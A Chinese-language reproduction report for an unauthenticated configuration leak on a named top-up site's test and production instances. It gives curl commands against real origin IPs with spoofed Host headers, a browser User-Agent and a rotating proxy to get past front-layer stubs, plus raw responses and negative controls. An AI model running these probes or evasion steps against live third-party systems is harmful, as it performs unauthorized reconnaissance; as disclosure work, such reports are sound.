# how2cs 系代充站 GET /api/order/configs：零鉴权回吐商品线与资金侧配置开关

同一套 Flask/Werkzeug 自研代充后端在两个实例上复现：**测试实例 testgpt.how2cs.cn（15 键）** 与
**生产实例 gpt.how2cs.cn（16 键，多 show_go_entry）**。两实例的 `/api/order/*` 均未做任何身份校验。

## 前置条件

- 零账号 / 零 Cookie / 零 Token / 零签名头
- **浏览器 UA 必带**（Chrome/130+）：curl 默认 UA 会命中前置层 `200/16B {"success":true}` 伪成功桩
- 域名直连被 RST 时改用「源站 IP + `Host: 域名`」并 `--noproxy '*'`
- **两个实例的出口条件不同，这是最常见的假阴性来源**：
  - `testgpt`：源站 43.136.58.156，`--noproxy '*'` 直连可命中
  - `gpt.how2cs.cn`：源站 81.71.137.211，**源 IP 直连会落 17B/207B 前置桩**，必须经 GW 代理
    随机 sid 出口（本例 `-x http://<proxy>:3010`，`-k`）才能命中真实生产实例

## 步骤 0：门禁 —— 先确认打到的是真实实例（必做）

生产实例用 `/api/order/prices` 做门禁，其 `200/824B` 与固定 md5 是「真身指纹」：

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -H 'Host: gpt.how2cs.cn' \
  https://81.71.137.211/api/order/prices -o gate.bin -w '[%{http_code} %{size_download}B]\n'
md5sum gate.bin     # 期望 200 / 824B / d4aa29bf330f3aff2e3a13efc62d0556
```
命中 `{"amount":179.0,"claude_amount":189.0,...}` 才继续。若拿到 17B / 207B，说明落的是前置桩，
换出口（GW 代理随机 sid）后重跑本条。

## 步骤 1：主判据 —— 匿名读订单配置（生产实例）

```http
GET /api/order/configs HTTP/1.1
Host: gpt.how2cs.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Origin: https://gpt.how2cs.cn
Referer: https://gpt.how2cs.cn/recharge-sc
（无 Cookie / 无 Authorization / 无签名头）
```

```http
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json
Content-Length: 579
Cache-Control: no-store, no-cache, must-revalidate, proxy-revalidate, max-age=0

{"data":{"gptpro_non_card_upgrade_blocked":"0","gptpro_order_enabled":"1","gptpro_paid_order_enabled":"1","gptpro_renewal_order_enabled":"1","gptpro_returning_order_enabled":"0","gptpro_upgrade_order_enabled":"1","gptprolite_non_card_upgrade_blocked":"0","gptprolite_order_enabled":"1","gptprolite_paid_order_enabled":"1","gptpromax_order_enabled":"1","invoice_external_submit_enabled":"1","pro_night_enabled":"0","recharge_eta_text":"","show_go_entry":"1","show_gptplus_account_entry":"1","team_sellable":"0"},"success":true,"timestamp":"...","version":"1.0.0"}
```

测试实例（43.136.58.156 + `Host: testgpt.how2cs.cn`）同路径回 `200 / 669B`，`data` 下 **15 键**，
值为 `gptpro_non_card_upgrade_blocked=1`、`invoice_external_submit_enabled=0`，无 `show_go_entry`。

## 步骤 2：阴性对照 —— 排除 catch-all

```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'Host: gpt.how2cs.cn' \
  https://81.71.137.211/api/order/configsZZQ -w '\n[%{http_code} %{size_download}B]\n'
# 期望 404 / 207B Werkzeug 原生 404 页（md5=e46c4e5e1fbc64b1bae9ebd9bcef7fcf）
```
测试实例侧用 `/api/admin/configs` 作对照，同样 `404 / 207B`。
200/579B（或 669B）与 404/207B 严格可分 ⇒ 200 是真实注册路由，不是兜底页。

## 判据

1. 请求里无任何身份字段（无 Cookie / Authorization / 签名头）
2. `200` + `Content-Type: application/json` + `success:true`
3. 响应带 `timestamp` / `version` 的自研业务壳，非通用中间件页
4. `data` 下 15（测试）/ 16（生产）个业务开关键：商品线可用性、续费/升级/回头客/非卡升级策略、
   发票外部提交、夜间 Pro、账号入口、团购可售性、充值 ETA 文案
5. 阴性对照 404/207B

## 两实例键名/值差集（用于识别部署形态）

- 生产新增键：`show_go_entry`（测试机无）
- 值差异：`invoice_external_submit_enabled` 0→1（生产已开外部发票提交通道）；
  `gptpro_non_card_upgrade_blocked` 1→0

## 常见失败原因

- curl 默认 UA → 前置层 `200/16B {"success":true}` 伪成功桩，必须浏览器 UA
- `gpt.how2cs.cn` 用源 IP 直连 → 17B/207B 前置桩；必须走 GW 代理出口（本例 `-x http://<proxy>:3010`）
- `testgpt` 域名直连 RST → 改用源站 IP + `Host` 头并 `--noproxy '*'`
- 上游 502/504（Flask 后端不可达）时无法在线重放，只能以历史真实报文为证
- 把 `/api/order/configs` 与 `/api/admin/configs` 搞混：后者不存在，回 404 是正常基线

## 危害边界

仅业务开关与一条 ETA 文案，不含商户号、支付通道名、费率、单笔限额数值、密钥、客服联系方式，
不构成订单库 / 凭证库 / 后台会话的直达路径 → **low**。

## 同批证伪（别重复踩）

- `/api/order/check-available-cards`：`?product_type=recharge`、`?productId=recharge`、不存在的
  `?product_type=ZZQNONEXIST_PRODUCT_9f3a` 三发均 `200 / 19B`，body 恒为 `{"available":true}`
  —— 恒定布尔桩，不查库存、不回吐卡库状态，**无泄露**。
- `POST /api/pro/cdks/public/check-usage`：空体与带 `{"cdkey":"..."}` 均 `404/552B` openresty 页
  （带 `CF-RAY` / `cf-cache-status: DYNAMIC`）；`GET /api/pro/` 回 `200/13730B`「抱歉，站点已暂停」。
  该前缀被反代到另一个经 Cloudflare 的已暂停独立站点，主站 Flask 不挂此路由（去前缀后
  `/pro/cdks/public/check-usage` → `404/207B` Werkzeug 原生页）⇒ 生产实例该面**不可达**。